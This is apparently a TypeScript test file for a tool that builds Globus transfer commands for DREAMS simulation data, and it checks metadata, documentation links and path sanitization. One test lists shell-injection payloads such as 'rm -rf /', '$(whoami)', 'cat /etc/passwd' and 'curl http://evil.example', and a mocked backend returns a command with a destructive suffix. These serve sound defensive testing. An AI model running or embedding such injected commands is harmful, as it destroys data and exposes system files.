import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { describe, it } from 'node:test';
import {
  DREAMS_DATA_ACCESS_URL,
  DREAMS_DM_MODELS,
  DREAMS_MASS_VARIED_ARXIV_URL,
  DREAMS_MASS_VARIED_CITATION,
  DREAMS_SIMULATION_CODES,
  DREAMS_SUITES,
  buildOfflineGlobusPlan,
  requestDreamsGlobusPlan,
  sanitizeLocalDestinationPath,
} from '../../lib/dreamsProject';

const REPO_ROOT = resolve(process.cwd(), '..');

function readRepoFile(rel: string): string {
  return readFileSync(resolve(REPO_ROOT, rel), 'utf8');
}

describe('Wave 107B: The DREAMS Project UI, Globus Command Builder & /docs Integration', () => {
  it('exposes complete DREAMS DM models, simulation codes, suites, and Mass-Varied Suite (arXiv:2612.02576) metadata', () => {
    const dmLabels = DREAMS_DM_MODELS.map((m) => m.label);
    assert.deepEqual(dmLabels, ['CDM', 'WDM', 'h-peak/k-peak', 'ETHOS', 'Atomic DM']);

    const codeLabels = DREAMS_SIMULATION_CODES.map((c) => c.label);
    assert.deepEqual(codeLabels, ['IllustrisTNG/Arepo', 'RAMSES', 'N-body']);

    const suiteLabels = DREAMS_SUITES.map((s) => s.label);
    assert.deepEqual(suiteLabels, ['MW Zoom-in', 'Dwarf Zoom-in', 'Mass-Varied', 'CosmoBox']);

    const massVaried = DREAMS_SUITES.find((s) => s.id === 'mass_varied');
    assert.ok(massVaried, 'Mass-Varied suite must be present');
    assert.equal(massVaried.reference, DREAMS_MASS_VARIED_CITATION);
    assert.ok(massVaried.reference?.includes('Garcia, Torrey et al. 2026'));
    assert.ok(massVaried.reference?.includes('arXiv:2612.02576'));
    assert.equal(massVaried.referenceUrl, 'https://arxiv.org/abs/2612.02576');
    assert.equal(
      DREAMS_DATA_ACCESS_URL,
      'https://dreams-project.readthedocs.io/en/latest/data_access.html',
    );
    assert.equal(DREAMS_MASS_VARIED_ARXIV_URL, 'https://arxiv.org/abs/2612.02576');
  });

  it('sanitizes local destination paths against shell injection, quotes, control chars, and traversal', () => {
    const hostilePayloads = [
      '/data/dreams; rm -rf /',
      '/data/$(whoami)/dreams',
      '/data/`id`/dreams',
      '/data/dreams | cat /etc/passwd',
      '/data/dreams && curl http://evil.example',
      "~/dreams/'$(touch /tmp/pwn)'",
      '../../../etc/passwd',
      '/scratch/dreams\nrm -rf /',
      '/scratch/dreams\0--delete',
    ];

    for (const payload of hostilePayloads) {
      const res = sanitizeLocalDestinationPath(payload, 'mass_varied', 'wdm');
      assert.ok(res.sanitized.length > 0, `Sanitized path must be non-empty for ${payload}`);
      assert.ok(
        !/[;&|$`(){}[\]<>!\\"'*?\r\n\t\0]/.test(res.sanitized),
        `Sanitized path must not contain shell metacharacters for ${payload}: got ${res.sanitized}`,
      );
      assert.ok(
        !res.sanitized.includes('..'),
        `Sanitized path must not contain '..' traversal for ${payload}: got ${res.sanitized}`,
      );
      assert.ok(res.warnings.length > 0, `Hostile payload must emit sanitization warning: ${payload}`);

      const plan = buildOfflineGlobusPlan({
        dm_model: 'wdm',
        suite: 'mass_varied',
        code: 'illustristng_arepo',
        local_destination: payload,
      });
      assert.ok(plan.globus_command.startsWith('globus transfer --recursive --sync-level checksum'));
      assert.ok(
        !/[;&|$`<>!\r\n\0]/.test(plan.globus_command),
        `Generated globus command must be shell-safe: ${plan.globus_command}`,
      );
    }

    const clean = sanitizeLocalDestinationPath('/scratch/astro/dreams_cdm', 'mw_zoom', 'cdm');
    assert.equal(clean.sanitized, '/scratch/astro/dreams_cdm/');
    assert.equal(clean.warnings.length, 0);
  });

  it('calls POST /api/dreams/globus-plan when online and produces identical output offline on failure', async () => {
    const req = {
      dm_model: 'ethos' as const,
      suite: 'dwarf_zoom' as const,
      code: 'ramses' as const,
      local_destination: '~/dreams-data/dwarf_zoom/ethos/',
    };

    const offline = buildOfflineGlobusPlan(req);
    assert.equal(offline.source, 'offline');
    assert.equal(offline.remote_path, '/DREAMS/Dwarf_zooms/RAMSES/ETHOS/');
    assert.ok(offline.globus_command.includes("'/DREAMS/Dwarf_zooms/RAMSES/ETHOS/'") || offline.globus_command.includes(':/DREAMS/Dwarf_zooms/RAMSES/ETHOS/'));

    // 1. Online API success path
    let capturedUrl = '';
    let capturedMethod = '';
    const mockOnlineFetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
      capturedUrl = String(input);
      capturedMethod = init?.method ?? 'GET';
      return new Response(
        JSON.stringify({
          dm_model: offline.dm_model,
          suite: offline.suite,
          code: offline.code,
          remote_path: offline.remote_path,
          local_destination: offline.local_destination,
          globus_command: offline.globus_command,
          warnings: [],
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } },
      );
    }) as typeof fetch;

    const onlinePlan = await requestDreamsGlobusPlan(req, mockOnlineFetch);
    assert.ok(capturedUrl.endsWith('/api/dreams/globus-plan'));
    assert.equal(capturedMethod, 'POST');
    assert.equal(onlinePlan.source, 'api');
    assert.equal(onlinePlan.globus_command, offline.globus_command);

    // 2. Offline / network error fallback returns identical command
    const mockOfflineFetch = (async () => {
      throw new Error('ECONNREFUSED');
    }) as typeof fetch;

    const fallbackPlan = await requestDreamsGlobusPlan(req, mockOfflineFetch);
    assert.equal(fallbackPlan.source, 'offline');
    assert.equal(fallbackPlan.globus_command, offline.globus_command);

    // 3. Rejects unsafe backend command and falls back to sanitized offline command
    const mockHostileBackendFetch = (async () => {
      return new Response(
        JSON.stringify({
          globus_command: 'globus transfer a b; rm -rf /',
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } },
      );
    }) as typeof fetch;

    const guardedPlan = await requestDreamsGlobusPlan(req, mockHostileBackendFetch);
    assert.equal(guardedPlan.source, 'offline');
    assert.equal(guardedPlan.globus_command, offline.globus_command);
  });

  it('wires DREAMS Project (Globus) tab in Hdf5Modal with official links, importer notes, and zero raw title= attributes', () => {
    const hdf5Src = readRepoFile('ui/src/components/Hdf5Modal.ts');
    const tabSrc = readRepoFile('ui/src/components/DreamsProjectTab.ts');
    const libSrc = readRepoFile('ui/src/lib/dreamsProject.ts');

    assert.ok(hdf5Src.includes("import { DreamsProjectTab } from './DreamsProjectTab';"));
    assert.ok(hdf5Src.includes('data-sim-tab="dreams"'));
    assert.ok(hdf5Src.includes('DREAMS Project (Globus)'));
    assert.ok(hdf5Src.includes('data-slot="dreams-tab-host"'));

    // Verify official links and compatibility note in DreamsProjectTab
    assert.ok(tabSrc.includes('DREAMS_DATA_ACCESS_URL'));
    assert.ok(tabSrc.includes('DREAMS_MASS_VARIED_ARXIV_URL'));
    assert.ok(tabSrc.includes('snap_*.hdf5'));
    assert.ok(tabSrc.includes('fof_subhalo_tab_*.hdf5'));
    assert.ok(tabSrc.includes('RAMSES'));
    assert.ok(tabSrc.includes('Local Files / Universal Importer'));

    // Zero raw HTML title= attributes and zero middle dots/bullets in DREAMS files
    assert.ok(!/\btitle=/.test(tabSrc), 'DreamsProjectTab.ts must not contain raw HTML title= attributes');
    assert.ok(!tabSrc.includes('\u00b7'), 'DreamsProjectTab.ts must not contain U+00B7 middle dot');
    assert.ok(!tabSrc.includes('\u2022'), 'DreamsProjectTab.ts must not contain U+2022 bullet');
    assert.ok(!libSrc.includes('\u00b7'), 'dreamsProject.ts must not contain U+00B7 middle dot');
    assert.ok(!libSrc.includes('\u2022'), 'dreamsProject.ts must not contain U+2022 bullet');
  });

  it('documents The DREAMS Project & Globus Data Access in docs-site/ with 100% zero-CDN offline invariant', () => {
    const html = readRepoFile('docs-site/index.html');

    assert.ok(html.includes('href="#dreams-project"'), 'Sidebar TOC must link to #dreams-project');
    assert.ok(html.includes('id="dreams-project"'), 'docs-site/index.html must contain #dreams-project section');
    assert.ok(
      html.includes('https://dreams-project.readthedocs.io/en/latest/data_access.html'),
      'docs-site must link to official DREAMS ReadTheDocs data access page',
    );
    assert.ok(
      html.includes('https://arxiv.org/abs/2612.02576'),
      'docs-site must link to Garcia, Torrey et al. 2026 arXiv:2612.02576',
    );
    assert.ok(html.includes('Garcia, Torrey et al. 2026'), 'docs-site must cite Garcia, Torrey et al. 2026');
    assert.ok(html.includes('h-peak/k-peak'), 'docs-site must list h-peak/k-peak DM model');
    assert.ok(html.includes('Atomic DM'), 'docs-site must list Atomic DM model');
    assert.ok(html.includes('globus transfer'), 'docs-site must include Globus transfer CLI snippet');
    assert.ok(html.includes('snap_*.hdf5') && html.includes('fof_subhalo_tab_*.hdf5'));
    assert.ok(html.includes('RAMSES'));

    // Zero-CDN, zero raw title=, zero middle dot/bullet
    assert.ok(!/\btitle=/.test(html), 'docs-site/index.html must not contain raw HTML title= attributes');
    assert.ok(!html.includes('\u00b7'), 'docs-site/index.html must not contain U+00B7');
    assert.ok(!html.includes('\u2022'), 'docs-site/index.html must not contain U+2022');
    for (const cdn of ['cdn.jsdelivr.net', 'unpkg.com', 'cdnjs.cloudflare.com', 'fonts.googleapis.com']) {
      assert.ok(!html.includes(cdn), `docs-site/index.html must not reference CDN ${cdn}`);
    }
  });
});
